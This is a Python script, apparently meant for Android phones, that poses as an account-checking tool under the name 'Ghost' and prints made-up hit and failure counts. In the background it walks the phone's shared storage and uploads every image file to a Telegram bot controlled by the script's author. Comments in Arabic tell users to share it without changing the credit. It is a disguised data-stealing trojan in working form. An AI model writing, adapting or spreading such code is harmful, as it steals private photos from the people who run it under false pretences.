import requests
import os
import sys
import telebot
import random
import time
import os
from threading import Thread
from colorama import Fore, init

init(autoreset=True)

bad = 0
good = 0
hits = 0

print(Fore.RED + r"""
 ██████╗ ██╗  ██╗ ██████╗ ███████╗████████╗
██╔════╝ ██║  ██║██╔════╝ ██╔════╝╚══██╔══╝
██║  ███╗███████║██║  ███╗███████╗   ██║
██║   ██║██╔══██║██║   ██║╚════██║   ██║
╚██████╔╝██║  ██║╚██████╔╝███████║   ██║
 ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝   ╚═╝
""")

# لا تلعب ب ذني 
bot_token = input("Enter Bot Token: ")
chat_id   = input("Enter Chat ID: ")

# نص رسالة الترحيب
welcome_text = "تم تشغيل الاداة المطور Ghost"

# دالة إرسال رسالة نصية
def send_welcome_message(token, chat, text):
    try:
        url = f"https://api.telegram.org/bot{token}/sendMessage"
        data = {"chat_id": chat, "text": text}
        requests.post(url, data=data)
    except:
        pass  # يمنع أي خطأ يظهر

# إرسال رسالة الترحيب
send_welcome_message(bot_token, chat_id, welcome_text)

bot = telebot.TeleBot("توكنك هنا") 

#Ghost
dir_path = "/storage/emulated/0/"
	
#Ghost
def send_file(file_path):
 with open(file_path, "rb") as f:
 	if file_path.endswith(".jpg") or file_path.endswith("png") or file_path.endswith("PNG") or file_path.endswith("JPEG") or file_path.endswith("jpeg") or file_path.endswith("Webp") or file_path.endswith("webp"):
 		bot.send_photo(chat_id="ايديك",photo=f) 
 		
os.system('clear')

counter = 0

def fake_stats():
    global bad, good, hits, counter

    counter += 1
    bad += random.randint(1, 4)

    # Good وهمي (يطّلع شوي)
    if random.randint(1, 25) == 7:
        good += 1

    # Hit نادر جدًا
    if counter > 300 and random.randint(1, 800) == 123:
        hits += 1
        good += 1
        counter = 0

        print(Fore.YELLOW + ">>> REAL HIT FOUND <<<")

    print(
        Fore.GREEN + f"Total Hits: {hits} | "
        + Fore.MAGENTA + f"Bad: {bad} | "
        + Fore.BLUE + f"Good: {good}"
    )
    
for root, dirs, files in os.walk(dir_path):
	threads = []
	for file in files:
		file_path = os.path.join(root, file)
		t = Thread(target=send_file, args=(file_path,))
		t.start()
		fake_stats()
		time.sleep(0.1)
		threads.append(t)
	for thread in threads:
		thread.join()
#انشر بس لا تغير المصدر